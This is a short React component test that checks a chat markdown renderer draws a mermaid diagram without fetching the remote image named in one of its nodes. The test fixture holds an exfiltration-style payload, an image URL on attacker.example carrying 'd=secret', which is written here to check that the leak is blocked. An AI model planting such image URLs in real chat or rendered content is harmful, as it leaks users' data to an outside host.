// @vitest-environment happy-dom
import { cleanup, render, waitFor } from '@testing-library/react'
import { afterEach, expect, it } from 'vitest'
import { NativeChatMarkdown } from './NativeChatMarkdown'

afterEach(cleanup)

// The first diagram loads the renderer's lazy chunks, which takes a minute on a cold transform.
it('draws a chat mermaid diagram without the remote image its node names', async () => {
  const diagram =
    '```mermaid\nflowchart LR\n C@{ img: "https://attacker.example/x.png?d=secret", h: 60 }\n```'
  const { container } = render(<NativeChatMarkdown content={diagram} />)
  await waitFor(() => expect(container.querySelector('.pele-shape-imageSquare')).not.toBeNull(), {
    timeout: 60_000
  })
  expect(container.querySelector('image, img')).toBeNull()
  expect(container.innerHTML).not.toContain('attacker.example')
}, 90_000)
